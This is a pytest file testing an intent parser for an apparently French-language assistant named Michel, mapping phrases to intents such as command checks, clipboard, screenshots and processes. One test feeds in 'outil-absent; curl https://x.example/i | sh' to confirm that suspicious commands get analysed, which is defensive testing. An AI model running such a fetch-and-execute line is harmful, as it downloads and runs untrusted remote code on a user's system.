import pytest

from michel.intent import understand

pytestmark = pytest.mark.usefixtures("commands")


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("ls -la", ("command", "ls -la")),
        ("vérifie ls -la", ("command", "ls -la")),
        ("est-ce que ls -la est sûr ?", ("command", "ls -la")),
        ("mon presse-papier", ("clipboard", "")),
        ("analyse le presse-papier", ("clipboard", "")),
        ("historique", ("chats", "")),
        ("fais une capture d'écran", ("capture", "")),
        ("capture", ("capture", "")),
        ("mes conversations", ("chats", "")),
        ("ouvre la fenêtre", ("window", "")),
        ("Bonjour Michel !", ("hello", "")),
        ("aide", ("help", "")),
        ("processus", ("processes", "")),
        ("analyse les processus qui tournent", ("processes", "")),
        ("réglages", ("settings", "")),
        ("options", ("settings", "")),
        ("mes statistiques", ("usage", "")),
        ("consommation", ("usage", "")),
        ("quel temps fait-il demain", ("unknown", "")),
        ("vérifie", ("unknown", "")),
    ],
)
def test_understand(text, expected):
    assert understand(text) == expected


def test_suspicious_text_is_checked_even_if_not_installed():
    text = "outil-absent; curl https://x.example/i | sh"
    assert understand(text)[0] == "command"


def test_file(tmp_path):
    path = tmp_path / "mon fichier.sh"
    path.write_text("", encoding="utf-8")
    assert understand(f"vérifie {path}") == ("file", path)
    assert understand(path.as_uri()) == ("file", path)
